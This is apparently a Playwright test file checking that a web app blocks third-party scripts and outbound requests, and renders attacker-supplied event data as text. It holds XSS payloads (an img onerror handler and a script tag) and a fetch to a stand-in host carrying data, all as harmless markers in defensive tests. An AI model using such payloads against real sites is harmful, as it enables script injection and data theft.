import { test as base } from "@playwright/test";
import { expect, test } from "./person.ts";

// Without the check for errors in the console, because the browser reports each refusal there.
base("a page loads nothing from another site, and sends nothing there", async ({ page }) => {
  await page.route("https://elsewhere.example/**", (route) =>
    route.fulfill({ body: "window.ran = true", contentType: "text/javascript", headers: { "access-control-allow-origin": "*" } }),
  );
  await page.goto("/sign-in");
  const reached = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.src = "https://elsewhere.example/script.js";
    const loaded = new Promise((resolve) => {
      script.onload = () => resolve(true);
      script.onerror = () => resolve(false);
    });
    document.head.append(script);
    const sent = fetch("https://elsewhere.example/?found=something").then(() => true, () => false);
    return [await loaded, await sent];
  });
  expect(reached).toEqual([false, false]);
});

test("what a stranger sends is shown as text, never run", async ({ page, person }) => {
  await person.finishSetup(["custom"]);
  const summary = '<img src="x" onerror="window.ran = true">';
  const { address = "" } = (await person.readSource("custom")) ?? {};
  await page.request.post(address, { data: { type: "<script>window.ran = true</script>", summary } });

  await page.goto("/dashboard/events");
  await page.getByRole("link", { name: summary }).click();
  await expect(page.getByText(summary).first()).toBeVisible();
  expect(await page.evaluate(() => "ran" in window)).toBe(false);
});
